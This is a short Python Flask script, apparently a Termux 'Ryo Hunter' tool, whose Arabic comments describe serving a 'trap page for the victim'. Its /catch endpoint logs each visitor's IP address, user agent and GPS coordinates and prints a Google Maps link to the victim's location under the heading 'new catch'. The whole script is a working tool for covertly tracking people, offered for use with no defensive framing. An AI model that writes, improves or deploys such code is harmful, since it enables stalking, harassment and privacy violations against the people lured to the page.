from flask import Flask, render_template, request
import datetime

app = Flask(__name__)

# دالة لتنسيق الألوان في التيرمكس
def colored(text, color):
    colors = {
        'red': '\033[1;31m',
        'green': '\033[1;32m',
        'yellow': '\033[1;33m',
        'blue': '\033[1;34m',
        'magenta': '\033[1;35m',
        'cyan': '\033[1;36m',
        'white': '\033[1;37m',
        'reset': '\033[0m'
    }
    return f"{colors[color]}{text}{colors['reset']}"

@app.route('/')
def home():
    # هنا نقوم بعرض صفحة الفخ للضحية
    return render_template('index.html')

@app.route('/catch', methods=['POST'])
def catch():
    data = request.json
    now = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    # طباعة شعار RYO HUNTER الفخم
    logo = f"""
{colored('=========================================', 'red')}
{colored('   _____ __     ______    __  ____  __NT ', 'red')}
{colored('  / ___// /_   / ____/___/ / / __ \\/ /__ ', 'red')}
{colored('  \\__ \\/ __ \\ / /_  / __  / / /_/ / //_/ ', 'red')}
{colored(' ___/ / / / // __/ / /_/ / / _, _/ ,<    ', 'red')}
{colored('/____/_/ /_//_/    \\__,_/_/_/ |_/_/|_|   ', 'red')}
{colored('        Created by: @Ryo_Shop            ', 'white')}
{colored('=========================================', 'red')}
    """
    print(logo)
    
    # تنسيق وطباعة المعلومات
    print(colored(f"[!] {now} - صيد جديد!", "yellow"))
    print(colored("-" * 20, "white"))
    print(f"{colored('[+] IP Address:', 'cyan')} {request.remote_addr}")
    print(f"{colored('[+] User Agent:', 'cyan')} {request.headers.get('User-Agent')}")
    
    # إذا حصلنا على الإحداثيات
    if 'lat' in data and 'lon' in data:
        lat = data['lat']
        lon = data['lon']
        print(f"{colored('[+] Latitude:', 'green')} {lat}")
        print(f"{colored('[+] Longitude:', 'green')} {lon}")
        print(f"{colored('[+] Google Map:', 'blue')} https://www.google.com/maps?q={lat},{lon}")
    
    print(colored("-" * 20, "white"))
    return "OK", 200

if __name__ == '__main__':
    print(colored("[+] سیرفر Ryo-Hunter جاهز للعمل على بورت 5000...", "green"))
    app.run(host='0.0.0.0', port=5000)

